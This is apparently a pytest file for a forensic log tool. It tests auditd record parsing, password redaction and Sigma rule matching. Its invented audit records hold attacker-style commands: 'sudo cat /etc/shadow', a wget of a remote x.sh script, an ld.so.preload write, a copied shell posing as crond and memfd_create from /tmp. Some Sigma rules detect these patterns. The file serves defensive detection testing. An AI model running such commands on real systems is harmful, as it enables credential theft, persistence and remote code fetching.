"""Linux audit records (audit.log, the ENRICHED format and ausearch -i) and the Sigma
auditd rules that read their fields.

Every record here is invented: hosts, users, paths and commands are made up, and
addresses are documentation ranges.
"""

from __future__ import annotations

import json
from datetime import UTC, datetime
from pathlib import Path
from typing import Any
from zoneinfo import ZoneInfo

import pytest

from tracewright.detect.run import _sigma_hits
from tracewright.detect.sigma import RuleError, compile_rule
from tracewright.ingest import auditd
from tracewright.ingest.applog import APPLOG_KEY
from tracewright.ingest.read import ReadError, iter_records
from tracewright.ingest.run import ingest_paths
from tracewright.redact import redact_arguments
from tracewright.store import CaseStore

_PASSWORD = "Synth" + "Value9x"
_GS = "\x1d"


def _hex(value: str) -> str:
    return value.encode().hex().upper()


RAW = [
    # An argument with a space is hex-encoded; the password follows its flag as its own argument.
    f'type=EXECVE msg=audit(1796670000.101:501): argc=5 a0="mysql" a1="-u" a2="app" a3="-p" a4="{_PASSWORD}"',
    f'type=EXECVE msg=audit(1796670000.102:502): argc=3 a0="sh" a1="-c" a2={_hex("cp /bin/sh /tmp/crond")}',
    (
        "type=SYSCALL msg=audit(1796670000.103:503): arch=c000003e syscall=42 success=no exit=-111"
        ' a0=3 a1=7ffd0a2b a2=10 a3=0 items=0 ppid=900 pid=901 auid=1000 uid=1000 euid=1000 ses=4 comm="curl"'
        f' exe="/usr/bin/curl" key="net_out"{_GS}ARCH=x86_64 SYSCALL=connect AUID="alex" UID="alex" EUID="alex"'
    ),
    f"type=PATH msg=audit(1796670000.104:504): item=0 name={_hex('/etc/ld.so.preload')} nametype=CREATE mode=0100644",
    f"type=PROCTITLE msg=audit(1796670000.105:505): proctitle={_hex('sudo\x00cat\x00/etc/shadow')}",
    (
        "type=USER_AUTH msg=audit(1796670000.106:506): pid=1200 uid=0 auid=4294967295 ses=4294967295"
        ' msg=\'op=PAM:authentication grantors=? acct="jordan" exe="/usr/sbin/sshd" hostname=192.0.2.44'
        " addr=192.0.2.44 terminal=ssh res=failed'"
    ),
    'node=lnx-b type=SERVICE_STOP msg=audit(1796670000.107:507): pid=1 uid=0 msg=\'unit=auditd comm="systemd"'
    ' exe="/usr/lib/systemd/systemd" res=success\'',
    "this line is not an audit record",
    "",
]

# ausearch -i prints local times, names in place of numbers and decoded arguments.
INTERPRETED = [
    "----",
    "time->Mon Dec  7 13:00:00 2026",
    "type=EXECVE msg=audit(12/07/2026 13:00:00.200:601) : argc=3 a0=chattr a1=-i a2=/etc/resolv.conf",
    "type=SYSCALL msg=audit(12/07/26 13:00:00.201:602) : arch=x86_64 syscall=memfd_create success=yes exit=3"
    " a0=0x55c0 a1=0x1 items=0 ppid=40 pid=41 auid=morgan uid=root comm=loader exe=/tmp/loader",
]


@pytest.fixture(scope="module")
def case(tmp_path_factory: pytest.TempPathFactory) -> CaseStore:
    root = tmp_path_factory.mktemp("auditd")
    logs = root / "logs"
    logs.mkdir()
    (logs / "audit.log").write_text("\n".join(RAW) + "\n", encoding="utf-8")
    (logs / "ausearch.log").write_text("\n".join(INTERPRETED) + "\n", encoding="utf-8")
    store = CaseStore(root / "case.duckdb")
    ingest_paths(store, [logs], workers=0, text_zone=ZoneInfo("America/Chicago"))
    store.rebuild_deduped(force=True)
    return store


def _row(store: CaseStore, serial: str, columns: str) -> tuple[Any, ...]:
    row = store.execute(
        f"SELECT {columns} FROM events WHERE json_extract_string(extra, '$.serial') = ?", [serial]
    ).fetchone()
    assert row is not None
    return tuple(row)


def _serials(store: CaseStore, logsource: dict[str, Any], detection: dict[str, Any]) -> list[str]:
    compiled = compile_rule({"title": "auditd", "logsource": logsource, "detection": detection})
    assert compiled.unknown_fields == []
    rows = store.execute(
        f"SELECT json_extract_string(extra, '$.serial') FROM events_deduped WHERE {compiled.where_sql}",
        compiled.params,
    ).fetchall()
    return sorted(str(row[0]) for row in rows)


def test_every_audit_record_is_stored_as_a_linux_audit_log(case: CaseStore) -> None:
    rows = case.execute("SELECT log_product, log_service, event_provider, count(*) FROM events GROUP BY ALL").fetchall()
    assert rows == [("linux", "auditd", "auditd", 9)]


def test_unreadable_line_is_counted_and_the_rest_is_read(tmp_path: Path) -> None:
    path = tmp_path / "audit.log"
    path.write_text("\n".join(RAW), encoding="utf-8")
    items = list(iter_records(path))
    assert [item for item in items if isinstance(item, ReadError)] == [ReadError(8, "auditd")]
    assert sum(1 for item in items if not isinstance(item, ReadError)) == 7


def test_plain_application_log_is_not_read_as_audit(tmp_path: Path) -> None:
    # An application log is now read as one, so a stray audit-looking line stays part of
    # the entry above it instead of becoming an audit record.
    path = tmp_path / "app.log"
    path.write_text("2026-12-07 13:00:00 INFO started\ntype=EXECVE without a header\n", encoding="utf-8")
    records = list(iter_records(path))
    assert len(records) == 1 and not isinstance(records[0], ReadError)
    entry = records[0][1][APPLOG_KEY]
    assert (
        isinstance(entry, dict) and entry["message"] == "2026-12-07 13:00:00 INFO started\ntype=EXECVE without a header"
    )


def test_execve_keeps_its_arguments_and_masks_the_password(case: CaseStore) -> None:
    process, command, extra = _row(case, "501", "process_name, process_command_line, extra")
    fields = json.loads(extra)
    assert process == "mysql"
    assert fields["a0"] == "mysql" and fields["a3"] == "-p"
    assert _PASSWORD not in command and _PASSWORD not in extra
    assert fields["a4"].startswith("[REDACTED:password")
    assert command.startswith("mysql -u app -p [REDACTED:password")
    message = _row(case, "501", "message")[0]
    assert _PASSWORD not in message


def test_hex_encoded_argument_is_decoded(case: CaseStore) -> None:
    command, extra = _row(case, "502", "process_command_line, extra")
    assert command == "sh -c cp /bin/sh /tmp/crond"
    assert json.loads(extra)["a2"] == "cp /bin/sh /tmp/crond"


def test_syscall_record_keeps_numbers_and_takes_enriched_names(case: CaseStore) -> None:
    user, user_id, outcome, process, extra = _row(case, "503", "user_name, user_id, event_outcome, process_name, extra")
    fields = json.loads(extra)
    # a0 to a3 of a syscall are numbers; "10" is not hex text to decode.
    assert (fields["a0"], fields["a2"]) == ("3", "10")
    assert (fields["SYSCALL"], fields["syscall"], fields["key"]) == ("connect", "42", "net_out")
    assert (user, user_id, outcome, process) == ("alex", "1000", "failure", "/usr/bin/curl")


def test_path_and_process_title_are_decoded(case: CaseStore) -> None:
    assert _row(case, "504", "event_category, file_path") == ("file", "/etc/ld.so.preload")
    assert _row(case, "505", "process_command_line") == ("sudo cat /etc/shadow",)


def test_user_space_record_reads_the_fields_inside_its_message(case: CaseStore) -> None:
    row = _row(case, "506", "event_category, user_name, source_ip, event_outcome, session_id, user_id")
    # The login user is unset (4294967295), so the account the record names is the user.
    assert row == ("authentication", "jordan", "192.0.2.44", "failure", None, None)
    assert _row(case, "507", "host_name, event_category") == ("lnx-b", "configuration")


def test_ausearch_output_uses_the_given_zone_and_names_the_syscall(case: CaseStore) -> None:
    when, command = _row(case, "601", "event_time, process_command_line")
    assert when == datetime(2026, 12, 7, 19, 0, 0, 200000)
    assert command == "chattr -i /etc/resolv.conf"
    user, extra = _row(case, "602", "user_name, extra")
    fields = json.loads(extra)
    # Interpreted values are already decoded; 0x55c0 stays as written.
    assert (fields["SYSCALL"], fields["a0"], fields["exe"]) == ("memfd_create", "0x55c0", "/tmp/loader")
    assert user == "morgan"


@pytest.mark.parametrize(
    ("detection", "serials"),
    [
        ({"s": {"type": "execve", "a0": "chattr", "a1|contains": "-i"}}, ["601"]),
        ({"s": {"type": "EXECVE", "a0": "sh", "a2|endswith": "/crond"}}, ["502"]),
        ({"s": {"type": "SYSCALL", "SYSCALL": "connect", "key": "net_out"}}, ["503"]),
        ({"s": {"type": "PATH", "name": "/etc/ld.so.preload", "nametype": "CREATE"}}, ["504"]),
        ({"s": {"type": "SERVICE_STOP", "unit": "auditd"}}, ["507"]),
        ({"s": {"SYSCALL": "memfd_create", "exe|startswith": "/tmp/"}}, ["602"]),
        ({"s": {"type": "EXECVE", "a4|exists": True}}, ["501"]),
        # A keyword list searches the record's text.
        ({"k": ["ld.so.preload"]}, ["504"]),
    ],
)
def test_auditd_rule_reads_the_record_fields(case: CaseStore, detection: dict[str, Any], serials: list[str]) -> None:
    condition = next(iter(detection))
    logsource = {"product": "linux", "service": "auditd"}
    assert _serials(case, logsource, {**detection, "condition": condition}) == serials


def test_other_rules_do_not_read_audit_field_names() -> None:
    rule = {
        "title": "not auditd",
        "logsource": {"product": "linux", "category": "process_creation"},
        "detection": {"s": {"a0": "chattr"}, "condition": "s"},
    }
    with pytest.raises(RuleError, match="unknown field"):
        compile_rule(rule)


def test_audit_field_name_outside_the_audit_pattern_is_not_read_from_extra() -> None:
    rule = {
        "title": "odd field",
        "logsource": {"product": "linux", "service": "auditd"},
        "detection": {"s": {"a0": "x"}, "t": {"odd.name": "y"}, "condition": "s or t"},
    }
    compiled = compile_rule(rule)
    assert compiled.unknown_fields == ["odd.name"]
    assert "odd.name" not in compiled.where_sql


def test_long_execve_keeps_the_fields_rules_check() -> None:
    args = " ".join(f'a{index}="x{index}"' for index in range(60))
    line = f"type=EXECVE msg=audit(1796670000.300:700): argc=60 {args}"
    record = auditd.parse_line(line)
    assert record is not None
    event = auditd.auditd_event(record)
    assert event is not None
    sealed = event.seal("audit.log", 1)
    fields = json.loads(sealed.extra)
    assert len(fields) <= 40
    assert [fields[f"a{index}"] for index in range(10)] == [f"x{index}" for index in range(10)]
    assert fields["type"] == "EXECVE" and fields["serial"] == "700"


def test_argument_logged_in_pieces_is_joined() -> None:
    first, second = _hex("/tmp/" + "x" * 10), _hex("y" * 10 + "/run.sh")
    line = f'type=EXECVE msg=audit(1796670000.400:800): argc=2 a0="bash" a1_len=40 a1[0]={first} a1[1]={second}'
    record = auditd.parse_line(line)
    assert record is not None
    assert record["fields"]["a1"] == "/tmp/" + "x" * 10 + "y" * 10 + "/run.sh"
    event = auditd.auditd_event(record)
    assert event is not None and event.process_command_line == "bash /tmp/" + "x" * 10 + "y" * 10 + "/run.sh"


def test_bad_time_or_huge_number_is_not_a_record() -> None:
    assert auditd.parse_line("type=EXECVE msg=audit(13/45/2026 13:00:00.200:1) : a0=x") is None
    assert auditd.parse_line("type=EXECVE msg=audit(999999999999:1): a0=x") is None


def test_raw_time_is_utc() -> None:
    record = auditd.parse_line('type=EXECVE msg=audit(1796670000.5:1): a0="id"')
    assert record is not None
    assert record["time"] == datetime.fromtimestamp(1796670000.5, tz=UTC).strftime("%Y-%m-%dT%H:%M:%S.500Z")


def test_separate_arguments_are_masked_as_one_command() -> None:
    masked, _prints = redact_arguments(["net", "user", "svc", _PASSWORD, "/add"])
    assert masked[:3] == ["net", "user", "svc"] and masked[4] == "/add"
    assert _PASSWORD not in masked[3]
    assert redact_arguments(["ls", "-la"]) == (["ls", "-la"], ())


def test_evidence_for_records_of_one_event_is_the_first_line(tmp_path: Path) -> None:
    # Records of one audit event share a time to the millisecond; the alert's evidence
    # starts at the earliest line and follows file order, whichever order the store
    # returns them in.
    lines = [
        f'type=PATH msg=audit(1796670000.222:900): item={index} name="/etc/ld.so.preload" nametype=CREATE'
        for index in range(6)
    ]
    logs = tmp_path / "logs"
    logs.mkdir()
    (logs / "audit.log").write_text("\n".join(lines) + "\n", encoding="utf-8")
    store = CaseStore(tmp_path / "case.duckdb")
    ingest_paths(store, [logs], workers=0)
    store.rebuild_deduped(force=True)
    rule = compile_rule(
        {
            "title": "preload",
            "logsource": {"product": "linux", "service": "auditd"},
            "detection": {"s": {"type": "PATH", "name": "/etc/ld.so.preload"}, "condition": "s"},
        }
    )
    alerts = _sigma_hits(store, rule)
    assert len(alerts) == 1
    in_order = [row[0] for row in store.execute("SELECT event_id FROM events ORDER BY src_line").fetchall()]
    assert len(in_order) == 6
    assert alerts[0].evidence_ids == in_order


def _ingest(tmp_path: Path, lines: list[str]) -> CaseStore:
    logs = tmp_path / "logs"
    logs.mkdir()
    (logs / "audit.log").write_text("\n".join(lines) + "\n", encoding="utf-8")
    store = CaseStore(tmp_path / "case.duckdb")
    ingest_paths(store, [logs], workers=0)
    return store


# One execve as auditd writes it: only the SYSCALL record names the user, session, program
# and result. A record of another event (serial 778) comes between them, as it can when
# two CPUs log at once.
EVENT = [
    "type=SYSCALL msg=audit(1796670100.500:777): arch=c000003e syscall=59 success=yes exit=0 a0=55d0"
    ' a1=55d1 a2=55d2 a3=0 items=2 ppid=880 pid=881 auid=1000 uid=0 euid=0 ses=7 comm="wget"'
    f' exe="/usr/bin/wget" key="exec"{_GS}ARCH=x86_64 SYSCALL=execve AUID="alex" UID="root"',
    'type=EXECVE msg=audit(1796670100.500:777): argc=2 a0="wget" a1="http://192.0.2.80/x.sh"',
    "type=SYSCALL msg=audit(1796670100.501:778): arch=c000003e syscall=2 success=no exit=-13 a0=1 a1=0"
    ' a2=0 a3=0 items=1 ppid=1 pid=2 auid=4294967295 uid=0 ses=4294967295 comm="cron" exe="/usr/sbin/cron"',
    'type=CWD msg=audit(1796670100.500:777): cwd="/tmp"',
    'type=PATH msg=audit(1796670100.500:777): item=0 name="/usr/bin/wget" nametype=NORMAL',
    f"type=PROCTITLE msg=audit(1796670100.500:777): proctitle={_hex('wget\x00http://192.0.2.80/x.sh')}",
    "type=EOE msg=audit(1796670100.500:777): ",
]


def test_records_of_one_event_share_its_user_session_program_and_result(tmp_path: Path) -> None:
    store = _ingest(tmp_path, EVENT)
    rows = store.execute(
        "SELECT event_code, user_name, user_id, session_id, process_name, event_outcome FROM events"
        " WHERE json_extract_string(extra, '$.serial') = '777' ORDER BY src_line"
    ).fetchall()
    assert [row[0] for row in rows] == ["SYSCALL", "EXECVE", "CWD", "PATH", "PROCTITLE", "EOE"]
    for code, user, user_id, session, process, outcome in rows:
        assert (user, user_id, session, outcome) == ("alex", "1000", "7", "success"), code
        # An EXECVE record keeps the program it names itself; the others take the SYSCALL's.
        assert process == ("wget" if code == "EXECVE" else "/usr/bin/wget"), code
    # The other event keeps its own values and none of this one's. It has no login user,
    # so the uid it ran as names it.
    other = store.execute(
        "SELECT user_name, user_id, session_id, process_name, event_outcome FROM events"
        " WHERE json_extract_string(extra, '$.serial') = '778'"
    ).fetchone()
    assert other == ("uid 0", "0", None, "/usr/sbin/cron", "failure")


def test_joined_fields_stay_out_of_the_fields_auditd_rules_read(tmp_path: Path) -> None:
    store = _ingest(tmp_path, EVENT)
    extra = store.execute("SELECT extra FROM events WHERE event_code = 'EXECVE'").fetchone()
    assert extra is not None
    fields = json.loads(extra[0])
    # A rule that checks an EXECVE record's uid or exe must not match fields that came from
    # the SYSCALL record.
    assert not {"auid", "AUID", "uid", "exe", "ses", "success"} & set(fields)


def test_records_listed_newest_first_are_still_joined(tmp_path: Path) -> None:
    store = _ingest(tmp_path, list(reversed(EVENT)))
    users = store.execute(
        "SELECT DISTINCT user_name FROM events WHERE json_extract_string(extra, '$.serial') = '777'"
    ).fetchall()
    assert users == [("alex",)]


def test_record_without_its_syscall_keeps_only_its_own_fields(tmp_path: Path) -> None:
    store = _ingest(tmp_path, EVENT[1:2])
    row = store.execute("SELECT user_name, session_id, process_name, event_outcome FROM events").fetchone()
    assert row == (None, None, "wget", "unknown")


def test_open_events_are_bounded_and_every_record_is_kept() -> None:
    joiner = auditd.EventJoiner()
    out: list[tuple[int, dict[str, Any]]] = []
    for number in range(1, 2001):
        record = auditd.parse_line(f'type=PATH msg=audit(1796670100.{number % 1000:03d}:{number}): name="/x"')
        assert record is not None
        out.extend(joiner.add(number, record))
        assert len(joiner._open) <= auditd._OPEN_EVENTS
    out.extend(joiner.flush())
    assert sorted(number for number, _ in out) == list(range(1, 2001))
    # One event that never ends is let out in pieces, not held whole.
    joiner = auditd.EventJoiner()
    released = 0
    for number in range(1, 1001):
        record = auditd.parse_line('type=PATH msg=audit(1796670100.000:5): name="/x"')
        assert record is not None
        released += len(joiner.add(number, record))
    assert released >= 1000 - auditd._EVENT_RECORDS


def test_daemon_record_with_text_after_its_header_is_read() -> None:
    record = auditd.parse_line(
        "type=DAEMON_CONFIG msg=audit(1796670100.477:34) config changed, auid=0 pid=1512 res=success"
    )
    assert record is not None
    assert record["type"] == "DAEMON_CONFIG"
    assert record["fields"]["pid"] == "1512"


def test_raw_log_user_is_named_by_number(tmp_path: Path) -> None:
    lines = [
        # Login user 1000 running a command as root through sudo: the login user names it.
        "type=SYSCALL msg=audit(1796670200.100:900): arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2"
        ' a2=3 a3=0 items=2 ppid=10 pid=11 auid=1000 uid=0 euid=0 ses=3 comm="id" exe="/usr/bin/id"',
        'type=EXECVE msg=audit(1796670200.100:900): argc=1 a0="id"',
        # A name in the record wins over any number.
        "type=USER_LOGIN msg=audit(1796670200.200:901): pid=5 uid=0 auid=1000 ses=3"
        ' msg=\'op=login acct="alex" exe="/usr/sbin/sshd" addr=192.0.2.44 res=success\'',
    ]
    store = _ingest(tmp_path, lines)
    rows = store.execute("SELECT event_code, user_name, user_id FROM events ORDER BY src_line").fetchall()
    assert rows == [("SYSCALL", "uid 1000", "1000"), ("EXECVE", "uid 1000", "1000"), ("USER_LOGIN", "alex", "1000")]
    rule = compile_rule(
        {
            "title": "id",
            "logsource": {"product": "linux", "service": "auditd"},
            "detection": {"s": {"type": "EXECVE", "a0": "id"}, "condition": "s"},
        }
    )
    store.rebuild_deduped(force=True)
    alerts = _sigma_hits(store, rule)
    assert [(entity.type, entity.value) for entity in alerts[0].entities if entity.type == "user"] == [
        ("user", "uid 1000")
    ]
